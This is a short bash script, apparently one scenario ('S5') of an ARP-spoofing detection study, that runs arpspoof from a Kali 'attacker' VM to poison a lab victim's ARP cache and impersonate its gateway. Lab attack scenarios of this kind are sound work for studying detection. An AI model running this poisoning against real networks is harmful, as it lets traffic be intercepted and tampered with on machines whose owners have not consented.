#!/bin/bash
# S5 — arpspoof one-way: Attacker poisons Victim's ARP cache
# Run on VM-Attacker (Kali Linux)
# Victim thinks gateway (192.168.3.1) is at attacker's MAC
# Usage: bash vm_attacker_s5.sh [duration_seconds]

IFACE="eth0"
VICTIM="192.168.3.100"
GATEWAY="192.168.3.1"
DURATION="${1:-600}"

echo "S5 — arpspoof one-way"
echo "  Poisoning: Victim ($VICTIM) -> fake gateway"
echo "  Duration : ${DURATION}s"
echo "  Press Ctrl+C to stop early."
echo ""

# Enable IP forwarding (optional — for actual MITM; not required for detection study)
# echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

timeout "$DURATION" sudo arpspoof -i "$IFACE" -t "$VICTIM" "$GATEWAY"

echo "S5 done."
